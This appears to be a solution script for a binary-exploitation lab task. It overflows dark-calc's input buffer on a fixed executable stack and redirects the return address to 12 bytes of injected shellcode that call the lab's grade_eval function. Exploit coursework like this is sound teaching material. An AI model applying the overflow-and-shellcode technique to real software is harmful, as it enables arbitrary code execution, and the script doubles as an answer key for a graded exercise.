#!/usr/bin/env python3
"""Task 2: run shellcode on dark-calc's fixed, executable stack.

init_fixed_stack() does:
    mmap(0x721000000000, 0x802000, PROT_READ|PROT_WRITE|PROT_EXEC,
         MAP_PRIVATE|MAP_ANONYMOUS|MAP_FIXED_NOREPLACE, -1, 0)
then __wrap_main() sets rsp = fixed_stack_top = 0x721000801000, so:

    input(): $rbp = 0x721000800fe0, &expression = $rbp-0x10 = 0x721000800fd0

The page below the guard page at 0x721000801000 is rwxp, so the 16-byte
buffer is both writable and executable.
"""
import struct
import sys

p64 = lambda x: struct.pack("<Q", x)

BUF = 0x721000800FD0        # &expression
OFF_TO_RET = 0x18

# grade_eval(4): 12 bytes
sc  = b"\xbf\x04\x00\x00\x00"   # mov edi, 4
sc += b"\xb8\x87\x1a\x40\x00"   # mov eax, 0x401a87  <grade_eval>
sc += b"\xff\xd0"               # call rax

payload  = sc + b"A" * (OFF_TO_RET - len(sc))
payload += p64(BUF)
payload += b"\n"

sys.stdout.buffer.write(payload)
